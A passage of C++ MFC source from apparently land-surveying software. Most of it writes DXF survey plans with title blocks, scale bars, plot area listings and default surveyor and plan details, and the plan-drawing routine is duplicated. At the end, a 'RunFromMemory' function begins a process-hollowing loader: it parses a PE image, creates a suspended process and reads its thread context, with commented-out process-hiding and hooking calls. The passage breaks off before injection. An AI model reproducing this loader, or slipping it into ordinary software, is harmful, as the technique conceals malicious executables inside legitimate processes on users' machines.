			if(txpy < minY + 30.0)
			{
				txpx = maxX + 15.0;
                mydxf.Text(txpx, txpy+10, CCreateDXF::m_AreaListingTextSize, 0.0, (char*)s.GetBuffer(), dw, dxf, 44, layer_areaListing);
				yf = -1;
			}
			if(block != blockList[i])
			{
				block = blockList[i];;
                mydxf.Text(txpx, txpy, CCreateDXF::m_AreaListingTextSize, 0, (char*)block.GetBuffer(), dw, dxf, 45, layer_areaListing);
				yf++;
				txpy = maxY - 10.0 - float(yf * 2);
			}
            CString BPA = plotList[i] + ":" + areaList[i];
//			plot = plotList[i];
//			strArea = areaList[i];
            mydxf.Text(txpx, txpy, CCreateDXF::m_AreaListingTextSize, 0, (char*)BPA.GetBuffer(), dw, dxf, 45, layer_areaListing);
//			dxf.Text(txpx, txpy, CCreateDXF::m_AreaListingTextSize, 0, (char*)plot.GetBuffer(), myDXFFile, 45, layer_areaListing);
//			dxf.Text(txpx + 14.0, txpy, CCreateDXF::m_AreaListingTextSize, 0, (char*)strArea.GetBuffer(), myDXFFile, 45, layer_areaListing);
            BPA.ReleaseBuffer();
		yf++;

	}
	plotList.RemoveAll();plotList.SetSize(0);
	blockList.RemoveAll();blockList.SetSize(0);
	areaList.RemoveAll();areaList.SetSize(0);
   }


	// write north point and some details
		s =_T("N");
		X = maxX;

        mydxf.Circle(10.0, X-1.0, maxY-1.0, dw, dxf, 44, layer_orientaion);
		mydxf.Text(X-3.0, maxY-3, 10.0, 0.0, (char*)s.GetBuffer(), dw, dxf, 44, layer_orientaion);
		X = minX + gapx*0.4;///float(ps.m_StandardSize);//40.0;
        Y = maxY - 2.0;//p30
	    // write title block
		s =_T("PLAN SHEWING PROPERTY");
		mydxf.Text(X, Y, CCreateDXF::m_OrPlanItemsTextSize, 0.0, (char*)s.GetBuffer(), dw, dxf, 44, layer_title_text);
		s =_T("SAID TO BELONG TO");
		mydxf.Text(X, Y-2.0, CCreateDXF::m_OrPlanItemsTextSize, 0.0, (char*)s.GetBuffer(), dw, dxf, 44,  layer_title_text);
		s = CCreateDXF::m_TitleOfSurvey; s = !s.IsEmpty() ? s : _T("Kehinde Isijola And Co"); 
		mydxf.Text(X, Y- 5.0, CCreateDXF::m_TitleTextSize, 0.0, (char*)s.GetBuffer(), dw, dxf, 44, layer_title_text);
		s =CCreateDXF::m_Locality; s = !s.IsEmpty() ? s : _T("Kehinde Isijola Avenue, Mowe");
		mydxf.Text(X, Y-8.0, CCreateDXF::m_OrPlanItemsTextSize, 0.0, (char*)s.GetBuffer(), dw, dxf, 44, layer_title_text);
		s =CCreateDXF::m_LGA; s = !s.IsEmpty() ? s : _T("Obafemi-Owode LGA");
		mydxf.Text(X, Y- 11.0, CCreateDXF::m_OrPlanItemsTextSize, 0.0, (char*)s.GetBuffer(), dw, dxf, 44, layer_title_text);
		s =CCreateDXF::m_Spr; s = !s.IsEmpty() ? s : _T("Ogun State");
		mydxf.Text(X, Y- 14.0 , CCreateDXF::m_OrPlanItemsTextSize, 0.0, (char*)s.GetBuffer(), dw, dxf,44, layer_title_text);
		s.Format(_T("Scale: 1: %d"), (int)CCreateDXF::m_Scale);
		mydxf.Text(X, Y- 17.0, CCreateDXF::m_ScaleTextSize, 0.0, (char*)s.GetBuffer(), dw, dxf, 44, layer_Scaletext);
		// draw graphic scale
//		Y = Y - 5.0;
		double X2 =X;
		float l=1.0;
		mydxf.Line(X, Y-21.0, X + 35.0, Y - 21.0, dw, dxf, 44, layer_Scalegraphics);// draw horizontals
		mydxf.Line(X, Y-23, X + 35.0, Y - 23.0, dw, dxf, 44, layer_Scalegraphics);
		for(int i = 0; i <= 8; i++)
		{
			mydxf.Line(X, Y-20.0, X, Y - 23.0, dw, dxf, layer_Scalegraphics);//draw verticals
			if(i==0)
			{		
				l = 0.5;
			    s.Format(_T("%4.2f"), CCreateDXF::m_Scale/100.0);s.Trim();
			}
			else if(i == 1)
			{
				l = 0.5;
			    s.Format(_T("%4.2f"), CCreateDXF::m_Scale/200.0);s.Trim();
			}
			else if(i == 2)
			{
				l = 1.0;// i == 2, 3, 4, etc
			    s.Format(_T("%4.2f"), (0) * CCreateDXF::m_Scale/100.0);s.Trim();
			}
			else// 3,4
			{
				l  = 1.0;// i == 2, 3, 4, etc
				s.Format(_T("%4.2f"), float(i - 2) * CCreateDXF::m_Scale/100.0);s.Trim();

			}
            		    
            int dot = s.Find('.');
		    s = s.Left(dot);
			mydxf.Text(X, Y - 20.0, CCreateDXF::m_ScaleTextSize, 90.0, (char*)s.GetBuffer(), dw, dxf,44, layer_Scalegraphics);
			X = X + l * CCreateDXF::m_Scale/100.0;
		}
        X = X2;
        if(plotList.GetCount() <= 3)
            {
                for(int i = 0; i < plotList.GetCount(); i++)
                {
                    CString bpa = "AREA : " + plotList[i] + " " + areaList[i];
			        mydxf.Text(X, (Y=Y-27.0-float(i)), CCreateDXF::m_AreaListingTextSize, 0, (char*)bpa.GetBuffer(), dw, dxf, 45, layer_areaListing);
                    bpa.ReleaseBuffer();
                }
            }
	// plan no, surveyor etc
		X = minX + 4.0;
        Y = minY + 9.0;
		s = _T("PLAN NO.");
		mydxf.Text(X, Y, CCreateDXF::m_PlanNoTextSize, 0, (char*)s.GetBuffer(), dw, dxf, 44, layer_planNo);
		s =CCreateDXF::m_PlanNo; s = !s.IsEmpty() ? s : _T("OG/0807/2012/54");
		mydxf.Text(X, Y-3, CCreateDXF::m_PlanNoTextSize, 0, (char*)s.GetBuffer(), dw, dxf, 44, layer_planNo);
		X = maxX - 40.0;
		s =CCreateDXF::m_SurName; s = !s.IsEmpty() ? s : _T("Kehinde O. A. Isijola, FNIS");
		mydxf.Text(X, Y, CCreateDXF::m_SurNameTextSize, 0, (char*)s.GetBuffer(), dw, dxf, 44, layer_signature);
		s =_T("Registered Surveyor");
		mydxf.Text(X, Y-3.0, CCreateDXF::m_SurNameTextSize, 0, (char*)s.GetBuffer(), dw, dxf, 44, layer_signature);
		s =CCreateDXF::m_DateOfSurvey; s = !s.IsEmpty() ? s : _T("20-11-2012");
		mydxf.Text(X, Y-6.0, CCreateDXF::m_DateTextSize, 0, (char*)s.GetBuffer(), dw, dxf, 44, layer_signature);
		s.ReleaseBuffer();
//		X = maxX - (maxX - minX )/6.0;
//		Y = maxY + 40.0;
//	dxf.DXFBorder(minX-gapx, minY-9-gapy, maxX+(maxX-minX)/3+gapx, maxY+((maxY-minY)/3)+gapy, myDXFFile, 44);
//	dxf.DXFGridLines(minX, minY-9, maxX+(maxX-minX)/3, maxY+((maxY-minY)/3), myDXFFile, 180);
    mydxf.DxfEnd(dw, dxf);

    delete dw;
    delete dxf;

	return true;
}
extern "C" BOOL CreateACADDXF(CMSFlexGrid* grid, int RowStart, int RowEnd, ACADOBJ ObjType, LISTTYPES trav)
{
	
//	DWORD dwFlags = OFN_HIDEREADONLY | OFN_OVERWRITEPROMPT | OFN_EXPLORER | OFN_CREATEPROMPT | OFN_NOCHANGEDIR;
	DWORD dwFlags = OFN_HIDEREADONLY | OFN_OVERWRITEPROMPT | OFN_EXPLORER | OFN_NOCHANGEDIR;

	CFileDialog  myFileDlg(TRUE, _T("dxf"), _T("DXFOutput.dxf"),dwFlags,_T("Data Exchange Format Files (*.dxf)|*.dxf|All Files (*.*)|*.*||"));
	myFileDlg.m_ofn.lpstrTitle = _T("Opening DXF File");

	myFileDlg.DoModal();
	CString myDXFFile = myFileDlg.GetPathName();


	CStringList PointhasBnPlotted;
	CStringList LinehasBnPlotted;
	CCreateDXF dxf;
	CString str;
	double minX=0.0, minY=0.0, maxX=0.0, maxY=0.0;
	dxf.DxfBegin(myDXFFile);
	
	
   
// open a file
	// get file dialog to open the data file
	long northingColsT, eastingColsT, heightColsT, pointIDColsT;

	int rs, n = 0,ri = 1;

	if(trav == traversing)
	{
	pointIDColsT = 1;
	northingColsT = 11;
	eastingColsT = 12;
	str.Format(IDS_HEIGHT_HEADER);
	heightColsT = GetHeaderCol(grid, str, 0L);
	ri = 3;
	}
	else
	{
	// get headers
	pointIDColsT = 0;
	str.Format(IDS_NORTHING_HEADER);
	northingColsT = GetHeaderCol(grid, str, 0L);
	str.Format(IDS_EASTING_HEADER);
	eastingColsT = GetHeaderCol(grid, str, 0L);
	str.Format(IDS_HEIGHT_HEADER);
	heightColsT = GetHeaderCol(grid, str, 0L);
	}
	double x1, y1, z1, x2, y2, z2;
	double X, Y;
	float nPts;
	CString fPoint, pointId, distance;
	CString strArea, block, plot;
	CGeometry geom;
	CStringArray plotList, blockList, areaList;

	bool maxmin = true;

	rs = RowStart;
	while (rs < RowEnd - 1)
	{

		while ((fPoint = grid->GetTextMatrix(rs, 0)).IsEmpty() || fPoint == _T("Point Id") )
				rs++;

		pointId = fPoint/* = grid->GetTextMatrix(rs, 0)*/;pointId.Trim();
		X = 0.0; Y = 0.0; nPts = 0.0;
		long arearowstart = rs;
		do 
		{// copy Z, N, E
			str=grid->GetTextMatrix(rs, heightColsT);
			z1 = Str2Dbl(str);
			str=grid->GetTextMatrix(rs, northingColsT);
			y1 = Str2Dbl(str);
			str=grid->GetTextMatrix(rs, eastingColsT);
			x1 = Str2Dbl(str);
			if(maxmin)
			{
			minX = x1;
			minY = y1;
			maxX = x1;
			maxY = y1;
			maxmin = false;
			}
			else
			{
			minX = min(minX, x1);
			minY = min(minY, y1);
			maxX = max(maxX, x1);
			maxY = max(maxY, y1);
			}
			
			X+=x1;
			Y+=y1;
			nPts+=1.0;
			if(ObjType == acad_point)
				dxf.Point(x1, y1, myDXFFile);
			else if(ObjType == acad_line)
			{
				CString thisline = pointId + grid->GetTextMatrix(rs+1, 0);thisline.Trim();
				CString thislineagain = (grid->GetTextMatrix(rs+1, 0)) .Trim() + pointId;
			//	thislineagain.Trim();

				str=grid->GetTextMatrix(rs+1, heightColsT);
				z2 = Str2Dbl(str);
				str=grid->GetTextMatrix(rs+1, northingColsT);
				y2 = Str2Dbl(str);
				str=grid->GetTextMatrix(rs+1, eastingColsT);
				x2 = Str2Dbl(str);


				CDms dms(geom.BearingFromXY(x1, y1, x2, y2));
				CDms rot(geom.AntiClockwiseAngleFromXY(x1, y1, x2, y2));
				distance.Format(_T("%12.3f"), geom.DistanceFromXY(x1, y1, x2, y2));
				double xx, yy, xd, yd, xsep, ysep;
				xd = x1 + (x2 - x1)/4.0;
				yd = y1 + (y2 - y1)/4.0;
				xx = x1 + (x2 - x1)/6.0;
				yy = y1 + (y2 - y1)/6.0;
				xsep = 2.5 * cos(dms.radian);
				ysep = 2.5 * sin(dms.radian);
                CString bds = dms.m_sResult + "\\P" + distance;
/*				POSITION pos;

				CString ls;
				for(int k=0; k < LinehasBnPlotted.GetCount(); k++)
				{
					pos = LinehasBnPlotted.FindIndex(k);
					ls += (CString)LinehasBnPlotted.GetAt(pos) + _T("\n");
				}
					AfxMessageBox(ls);
*/
				if ( LinehasBnPlotted.Find(thisline) == NULL && LinehasBnPlotted.Find(thislineagain) == NULL) // Hunt for thisline or thislineagain
				{
					dxf.Line(x1, y1, x2, y2, myDXFFile, 45, layer_bline);
					dxf.Text(xd + xsep, yd + ysep, CCreateDXF::m_dbTextSize, rot.degrees, (char*)distance.GetBuffer(), myDXFFile, 45, layer_vector);
					dxf.Text(xx - xsep, yy - ysep, CCreateDXF::m_dbTextSize, rot.degrees, (char*)dms.m_sResult.GetBuffer(), myDXFFile, 45 , layer_vector);
                 //   dxf.Text(xd + xsep, yd + ysep, CCreateDXF::m_dbTextSize, rot.degrees, (char*)bds.GetBuffer(),myDXFFile, 45, layer_vector);
                        
                    LinehasBnPlotted.AddHead(thisline);
				}
				if(PointhasBnPlotted.Find(pointId) == NULL)
				{
					dxf.Point(x1, y1, myDXFFile, 45, layer_PointMarker);
					dxf.Text(x1-1.0, y1-1.0, CCreateDXF::m_beaconIdTextSize, rot.degrees+90.0, (char*)pointId.GetBuffer(), myDXFFile, 45,  layer_beaconId);
					PointhasBnPlotted.AddHead(pointId);
				}
			}
			rs++; if(rs > RowEnd - 1)
				break;
		pointId = grid->GetTextMatrix(rs, 0L);
		}while (fPoint != pointId);// end doloop
		
		if(/*rs < RowEnd - 1 ||*/ CCreateDXF::m_ShowArea)
		{// for every plot write
			double area = geom.Area(grid, arearowstart, rs, northingColsT, eastingColsT);
			plot =grid->GetTextMatrix(rs-3, 6L); plot.Trim();
			block=grid->GetTextMatrix(rs-4, 6L); block.Trim();

			dxf.Text(X/nPts, Y/nPts-1, CCreateDXF::m_BlockPlotTextSize, 0, (char*)block.GetBuffer(), myDXFFile, 45, layer_plot_Ids);
			dxf.Text(X/nPts, Y/nPts-3, CCreateDXF::m_BlockPlotTextSize, 0, (char*)plot.GetBuffer(), myDXFFile, 45, layer_plot_Ids);
			strArea = grid->GetTextMatrix(rs, 6L);
			strArea = strArea.Right(strArea.GetLength() - 6);strArea.Trim();
			dxf.Text(X/nPts-3, Y/nPts-5, CCreateDXF::m_BlockPlotTextSize, 0, (char*)strArea.GetBuffer(), myDXFFile, 45, layer_area);

			plotList.Add(plot); blockList.Add(block); areaList.Add(strArea);
		}

	rs++;
	}// end whileloop
	//plot border round the plan
	//     minX-g, maxY+g               minX+g, maxY+g
	//      ____________________________
	//		|                          |
	//		|                          |
	//		|                          |
	//		|      map border          |
	//      |                          |
	//      |                          |
	//      |                          |
	//      |__________________________|
	//      minX-g, maxY-g             maxX+g, minY-g
			
	double roundingFactorX = CCreateDXF::m_Scale / CCreateDXF::m_GridIntervalX;
	double roundingFactorY = CCreateDXF::m_Scale / CCreateDXF::m_GridIntervalY;
	double oxw = maxX - minX;
	double oyw = maxY - minY;

//	minX = floor((minX/roundingFactorX)*roundingFactorX -roundingFactorX);// rounding off to grid interval
//	maxX = floor((maxX/roundingFactorX)*roundingFactorX +roundingFactorX);
 //   minX = minX-(maxX-minX)*0.5;
 //   maxX = maxX+(maxX-minX)*0.5;
 //   minY = minY-(maxY-minY)*0.5;
 //   maxY = maxY+(maxY-minY)*0.5;

	CPaperSize ps;
	double xw = (maxX - minX)*1000/CCreateDXF::m_Scale;
	double yw = (maxY - minY)*1000/CCreateDXF::m_Scale;
	CSize size(ps.GetPaperSize(xw, yw));//paper size gap in millimetre

	double gapx = size.cx * CCreateDXF::m_Scale/1000.0;// drawing unit
	double gapy = size.cy * CCreateDXF::m_Scale/1000.0;
    maxY = minY+2.5*gapy;
    minY = minY - 0.5*gapy;
    maxX = minX+1.5*gapx;///float(ps.m_StandardSize);
    minX = minX-gapx*0.5;///float(ps.m_StandardSize);// centre plotting along east-west

	int nSpacesX = (maxX - minX)/CCreateDXF::m_GridIntervalX + 0.5;
	int nSpacesY = (maxY - minY)/CCreateDXF::m_GridIntervalY + 0.5;
    maxY = minY + nSpacesY * CCreateDXF::m_GridIntervalY;
    maxX = minX + nSpacesX * CCreateDXF::m_GridIntervalX;

    float bG = CCreateDXF::m_BorderGap+ps.m_StandardSize;
	dxf.DXFGridLines(minX, minY, maxX, maxY, myDXFFile, 180);
	dxf.DXFBorder(minX-bG, minY-bG, maxX+bG, maxY+bG, myDXFFile, 44);
 	CString s =_T("Area Listing");
   if (plotList.GetCount() > 3)
    {
	double txpx = minX-bG;
	double txpy;
	int yf=0;
/*
	int i,j;
	CStringArray fblockList, fplotList, fareaList;
	for(i = 0; i < blockList.GetCount(); i++)
	{
		block = blockList[i];
		for(j = i; j < blockList.GetCount(); j++)
			if(block == blockList[j])
			{
				fplotList.Add(plotList[j]);
				fareaList.Add(areaList[j]);
			}
			fblockList.Add(block);
	}
	plotList.RemoveAll();plotList.SetSize(0);
	blockList.RemoveAll();blockList.SetSize(0);
	areaList.RemoveAll();areaList.SetSize(0);
	*/
	block = _T("none");
	dxf.Text(minX-bG+1, maxY-8.0, CCreateDXF::m_AreaListingTextSize, 0.0, (char*)s.GetBuffer(), myDXFFile, 44, layer_areaListing);
	for(int i = 0; i < plotList.GetCount(); i++)
	{
		    txpy = maxY - 10.0 - float(yf * 2);
			if(txpy < minY + 30.0)
			{
				txpx = maxX + 15.0;
				dxf.Text(txpx, txpy+10, CCreateDXF::m_AreaListingTextSize, 0.0, (char*)s.GetBuffer(), myDXFFile, 44, layer_areaListing);
				yf = -1;
			}
			if(block != blockList[i])
			{
				block = blockList[i];;
				dxf.Text(txpx, txpy, CCreateDXF::m_AreaListingTextSize, 0, (char*)block.GetBuffer(), myDXFFile, 45, layer_areaListing);
				yf++;
				txpy = maxY - 10.0 - float(yf * 2);
			}
            CString BPA = plotList[i] + ":" + areaList[i];
//			plot = plotList[i];
//			strArea = areaList[i];
			dxf.Text(txpx, txpy, CCreateDXF::m_AreaListingTextSize, 0, (char*)BPA.GetBuffer(), myDXFFile, 45, layer_areaListing);
//			dxf.Text(txpx, txpy, CCreateDXF::m_AreaListingTextSize, 0, (char*)plot.GetBuffer(), myDXFFile, 45, layer_areaListing);
//			dxf.Text(txpx + 14.0, txpy, CCreateDXF::m_AreaListingTextSize, 0, (char*)strArea.GetBuffer(), myDXFFile, 45, layer_areaListing);
            BPA.ReleaseBuffer();
		yf++;

	}
	plotList.RemoveAll();plotList.SetSize(0);
	blockList.RemoveAll();blockList.SetSize(0);
	areaList.RemoveAll();areaList.SetSize(0);
   }


	{
	// write north point and some details
		s =_T("N");
		X = maxX;

		dxf.Circle(10.0, X-1.0, maxY-1.0, myDXFFile, 44, layer_orientaion);
		dxf.Text(X-3.0, maxY-3, 10.0, 0.0, (char*)s.GetBuffer(), myDXFFile, 44, layer_orientaion);
		X = minX + gapx*0.4;///float(ps.m_StandardSize);//40.0;
        Y = maxY - 2.0;//p30
	// write title block
		s =_T("PLAN SHEWING PROPERTY");
		dxf.Text(X, Y, CCreateDXF::m_OrPlanItemsTextSize, 0.0, (char*)s.GetBuffer(), myDXFFile, 44, layer_title_text);
		s =_T("SAID TO BELONG TO");
		dxf.Text(X, Y-2.0, CCreateDXF::m_OrPlanItemsTextSize, 0.0, (char*)s.GetBuffer(), myDXFFile, 44,  layer_title_text);
		s = CCreateDXF::m_TitleOfSurvey; s = !s.IsEmpty() ? s : _T("Kehinde Isijola And Co"); 
		dxf.Text(X, Y- 5.0, CCreateDXF::m_TitleTextSize, 0.0, (char*)s.GetBuffer(), myDXFFile, 44, layer_title_text);
		s =CCreateDXF::m_Locality; s = !s.IsEmpty() ? s : _T("Kehinde Isijola Avenue, Mowe");
		dxf.Text(X, Y-8.0, CCreateDXF::m_OrPlanItemsTextSize, 0.0, (char*)s.GetBuffer(), myDXFFile, 44, layer_title_text);
		s =CCreateDXF::m_LGA; s = !s.IsEmpty() ? s : _T("Obafemi-Owode LGA");
		dxf.Text(X, Y- 11.0, CCreateDXF::m_OrPlanItemsTextSize, 0.0, (char*)s.GetBuffer(), myDXFFile, 44, layer_title_text);
		s =CCreateDXF::m_Spr; s = !s.IsEmpty() ? s : _T("Ogun State");
		dxf.Text(X, Y- 14.0 , CCreateDXF::m_OrPlanItemsTextSize, 0.0, (char*)s.GetBuffer(), myDXFFile,44, layer_title_text);
		s.Format(_T("Scale: 1: %d"), (int)CCreateDXF::m_Scale);
		dxf.Text(X, Y- 17.0, CCreateDXF::m_ScaleTextSize, 0.0, (char*)s.GetBuffer(), myDXFFile, 44, layer_Scaletext);
		// draw graphic scale
//		Y = Y - 5.0;
		double X2 =X;
		float l=1.0;
		dxf.Line(X, Y-21.0, X + 35.0, Y - 21.0, myDXFFile, 44, layer_Scalegraphics);// draw horizontals
		dxf.Line(X, Y-23, X + 35.0, Y - 23.0, myDXFFile, 44, layer_Scalegraphics);
		for(int i = 0; i <= 8; i++)
		{
			dxf.Line(X, Y-20.0, X, Y - 23.0, myDXFFile, layer_Scalegraphics);//draw verticals
			if(i==0)
			{		
				l = 0.5;
			s.Format(_T("%4.2f"), CCreateDXF::m_Scale/100.0);s.Trim();
			}
			else if(i == 1)
			{
				l = 0.5;
			s.Format(_T("%4.2f"), CCreateDXF::m_Scale/200.0);s.Trim();
			}
			else if(i == 2)
			{
				l = 1.0;// i == 2, 3, 4, etc
			s.Format(_T("%4.2f"), (0) * CCreateDXF::m_Scale/100.0);s.Trim();
			}
			else// 3,4
			{
				l  = 1.0;// i == 2, 3, 4, etc
				s.Format(_T("%4.2f"), float(i - 2) * CCreateDXF::m_Scale/100.0);s.Trim();

			}
            		    
            int dot = s.Find('.');
		    s = s.Left(dot);
			dxf.Text(X, Y - 20.0, CCreateDXF::m_ScaleTextSize, 90.0, (char*)s.GetBuffer(), myDXFFile,44, layer_Scalegraphics);
			X = X + l * CCreateDXF::m_Scale/100.0;
		}
        X = X2;
        if(plotList.GetCount() <= 3)
          {
            for(int i = 0; i < plotList.GetCount(); i++)
            {
            CString bpa = "AREA : " + plotList[i] + " " + areaList[i];
			dxf.Text(X, (Y=Y-27.0-float(i)), CCreateDXF::m_AreaListingTextSize, 0, (char*)bpa.GetBuffer(), myDXFFile, 45, layer_areaListing);
            bpa.ReleaseBuffer();
            }
          }
	// plan no, surveyor etc
		X = minX + 4.0;
        Y = minY + 9.0;
		s = _T("PLAN NO.");
		dxf.Text(X, Y, CCreateDXF::m_PlanNoTextSize, 0, (char*)s.GetBuffer(), myDXFFile, 44, layer_planNo);
		s =CCreateDXF::m_PlanNo; s = !s.IsEmpty() ? s : _T("OG/0807/2012/54");
		dxf.Text(X, Y-3, CCreateDXF::m_PlanNoTextSize, 0, (char*)s.GetBuffer(), myDXFFile, 44, layer_planNo);
		X = maxX - 40.0;
		s =CCreateDXF::m_SurName; s = !s.IsEmpty() ? s : _T("Kehinde O. A. Isijola, FNIS");
		dxf.Text(X, Y, CCreateDXF::m_SurNameTextSize, 0, (char*)s.GetBuffer(), myDXFFile, 44, layer_signature);
		s =_T("Registered Surveyor");
		dxf.Text(X, Y-3.0, CCreateDXF::m_SurNameTextSize, 0, (char*)s.GetBuffer(), myDXFFile, 44, layer_signature);
		s =CCreateDXF::m_DateOfSurvey; s = !s.IsEmpty() ? s : _T("20-11-2012");
		dxf.Text(X, Y-6.0, CCreateDXF::m_DateTextSize, 0, (char*)s.GetBuffer(), myDXFFile, 44, layer_signature);
		s.ReleaseBuffer();
//		X = maxX - (maxX - minX )/6.0;
//		Y = maxY + 40.0;
//	dxf.DXFBorder(minX-gapx, minY-9-gapy, maxX+(maxX-minX)/3+gapx, maxY+((maxY-minY)/3)+gapy, myDXFFile, 44);
//	dxf.DXFGridLines(minX, minY-9, maxX+(maxX-minX)/3, maxY+((maxY-minY)/3), myDXFFile, 180);
}
	dxf.DxfEnd(myDXFFile);

	return true;
}
extern "C" void SetAutoCADParams()
{
	CAutoCadParms acp;
//AutoCAD Settings
	/*
	acp.m_PlanNo = CCreateDXF::m_PlanNo;
	acp.m_SurName = CCreateDXF::m_SurName;
	acp.m_TitleOfSurvey = CCreateDXF::m_TitleOfSurvey;
	acp.m_Locality = CCreateDXF::m_Locality;
	acp.m_LGA = CCreateDXF::m_LGA;
	acp.m_Spr = CCreateDXF::m_Spr;
	acp.m_DateOfSurvey = CCreateDXF::m_DateOfSurvey;
	acp.m_Scale = CCreateDXF::m_Scale;
	acp.m_dbTextSize = CCreateDXF::m_dbTextSize;
	acp.m_beaconIdTextSize = CCreateDXF::m_beaconIdTextSize;
	acp.m_coordTextSize = CCreateDXF::m_coordTextSize;
	acp.m_PlanNoTextSize = CCreateDXF::m_PlanNoTextSize;
	acp.m_SurNameTextSize = CCreateDXF::m_SurNameTextSize;
	acp.m_DateTextSize = CCreateDXF::m_DateTextSize;
	acp.m_TitleTextSize = CCreateDXF::m_TitleTextSize;
	acp.m_TitleBuddyTextSize = CCreateDXF::m_TitleBuddyTextSize;
	acp.m_PointStyle = CCreateDXF::m_PointStyle;
	acp.m_OrientTextSize = CCreateDXF::m_OrientTextSize;
	acp.m_ScaleText = CCreateDXF::m_ScaleText;
	acp.m_OrPlanItemsTextSize = CCreateDXF::m_OrPlanItemsTextSize;
	acp.m_BorderGap = CCreateDXF::m_BorderGap;
	acp.m_GridIntervalX = CCreateDXF::m_GridIntervalX;
	acp.m_GridIntervalY = CCreateDXF::m_GridIntervalY;
    acp.m_ShowArea = CCreateDXF::m_ShowArea;
	*/

	if(acp.DoModal() == IDOK)
	{
		//AutoCAD Settings
		CCreateDXF::m_PlanNo = acp.m_PlanNo;
		CCreateDXF::m_SurName = acp.m_SurName;
		CCreateDXF::m_TitleOfSurvey = acp.m_TitleOfSurvey;
		CCreateDXF::m_Locality = acp.m_Locality;
		CCreateDXF::m_LGA = acp.m_LGA;
		CCreateDXF::m_Spr = acp.m_Spr;
		CCreateDXF::m_DateOfSurvey = acp.m_DateOfSurvey;
		CCreateDXF::m_Scale = acp.m_Scale;
		CCreateDXF::m_dbTextSize = acp.m_dbTextSize;
		CCreateDXF::m_beaconIdTextSize = acp.m_beaconIdTextSize;
		CCreateDXF::m_coordTextSize = acp.m_coordTextSize;
		CCreateDXF::m_PlanNoTextSize = acp.m_PlanNoTextSize;
		CCreateDXF::m_SurNameTextSize = acp.m_SurNameTextSize;
		CCreateDXF::m_DateTextSize = acp.m_DateTextSize;
		CCreateDXF::m_TitleTextSize = acp.m_TitleTextSize;
		CCreateDXF::m_TitleBuddyTextSize = acp.m_TitleBuddyTextSize;
		CCreateDXF::m_PointStyle = acp.m_PointStyle;
		CCreateDXF::m_OrientTextSize = acp.m_OrientTextSize;
		CCreateDXF::m_ScaleText = acp.m_ScaleText;
		CCreateDXF::m_OrPlanItemsTextSize = acp.m_OrPlanItemsTextSize;
		CCreateDXF::m_BorderGap = acp.m_BorderGap;
		CCreateDXF::m_GridIntervalX = acp.m_GridIntervalX;
		CCreateDXF::m_GridIntervalY = acp.m_GridIntervalY;
        CCreateDXF::m_ShowArea = acp.m_ShowArea;
		CCreateDXF::m_UpdateRegistry = true;
		//CCreateDXF::m_Origin = acp.m_Origin;

	}

}
extern "C" int sepTerms(CString& strAngle, CStringArray& sArray)
{
	 int i = 0, curPos = 0;
	 for (int i = 0; i < sArray.GetSize(); i++)
		delete sArray[i]; // free objects before resetting array size.         
	 sArray.SetSize(0);

	 CString str = strAngle.Tokenize(_T(" "), curPos);
	 do 
		{
			sArray.Add(str);
			str = strAngle.Tokenize(_T(" "), curPos);
		}while(str != _T(""));

	return sArray.GetSize();

}
extern "C" bool GetNextString(CString& strNext, FILE* pStream)
{
	LPTSTR lpsz = strNext.GetBuffer(MAX_BUFLEN);

	// This routine identifies the next string that needs to be
	// read from the file stream
	BOOL bStop = FALSE;
	while (!bStop) 
	{
		if (_fgetts(lpsz, MAX_BUFLEN, pStream) == NULL) 
		{
			// We have either reached EOF or enocuntered some problem
			// In both cases reset the pointer to the beginning of the file
			// This behavior is same as VC++ Tips file
			return false;
		} 
		else 
		{
				bStop = TRUE;
		}
	}
	strNext.ReleaseBuffer();
	return true;
}
extern "C" void RunFromMemory(char* pImage,char* pPath)
{
	DWORD dwWritten = 0;
	DWORD dwHeader = 0; 
	DWORD dwImageSize = 0;
	DWORD dwSectionCount = 0;
	DWORD dwSectionSize = 0;
	DWORD firstSection = 0;
	DWORD previousProtection = 0;
	DWORD jmpSize = 0;

	IMAGE_NT_HEADERS INH;
	IMAGE_DOS_HEADER IDH;
	IMAGE_SECTION_HEADER Sections[1000];

	PROCESS_INFORMATION peProcessInformation;
	STARTUPINFO peStartUpInformation;
	CONTEXT pContext;

	char* pMemory;
	char* pFile;
	memcpy(&IDH,pImage,sizeof(IDH));
	memcpy(&INH,(void*)((DWORD)pImage+IDH.e_lfanew),sizeof(INH));
		
	dwImageSize = INH.OptionalHeader.SizeOfImage;
	pMemory = (char*)malloc(dwImageSize);
	memset(pMemory,0,dwImageSize);
	pFile = pMemory;

	dwHeader = INH.OptionalHeader.SizeOfHeaders;
	firstSection = (DWORD)(((DWORD)pImage+IDH.e_lfanew) + sizeof(IMAGE_NT_HEADERS));
	memcpy(Sections,(char*)(firstSection),sizeof(IMAGE_SECTION_HEADER)*INH.FileHeader.NumberOfSections);

	memcpy(pFile,pImage,dwHeader);

	if((INH.OptionalHeader.SizeOfHeaders % INH.OptionalHeader.SectionAlignment)==0)
	{
		jmpSize = INH.OptionalHeader.SizeOfHeaders;
	}
	else
	{
		jmpSize = INH.OptionalHeader.SizeOfHeaders / INH.OptionalHeader.SectionAlignment;
		jmpSize += 1;
		jmpSize *= INH.OptionalHeader.SectionAlignment;
	}

	pFile = (char*)((DWORD)pFile + jmpSize);

	for(dwSectionCount = 0; dwSectionCount < INH.FileHeader.NumberOfSections; dwSectionCount++)
	{
		jmpSize = 0;
		dwSectionSize = Sections[dwSectionCount].SizeOfRawData;
		memcpy(pFile,(char*)(pImage + Sections[dwSectionCount].PointerToRawData),dwSectionSize);
		
		if((Sections[dwSectionCount].Misc.VirtualSize % INH.OptionalHeader.SectionAlignment)==0)
		{
			jmpSize = Sections[dwSectionCount].Misc.VirtualSize;
		}
		else
		{
			jmpSize = Sections[dwSectionCount].Misc.VirtualSize / INH.OptionalHeader.SectionAlignment;
			jmpSize += 1;
			jmpSize *= INH.OptionalHeader.SectionAlignment;
		}
		pFile = (char*)((DWORD)pFile + jmpSize);
	}


	memset(&peStartUpInformation,0,sizeof(STARTUPINFO));
	memset(&peProcessInformation,0,sizeof(PROCESS_INFORMATION));
	memset(&pContext,0,sizeof(CONTEXT));

	peStartUpInformation.cb = sizeof(peStartUpInformation);
	if(CreateProcess(NULL,(LPWSTR)pPath,NULL,NULL,false,CREATE_SUSPENDED, NULL,NULL,&peStartUpInformation,&peProcessInformation))
	{
//		hideProcess(peProcessInformation.dwProcessId);
//		startHook(peProcessInformation.hProcess);
		pContext.ContextFlags = CONTEXT_FULL;
		GetThreadContext(peProcessInformation.hThread,&pContext);
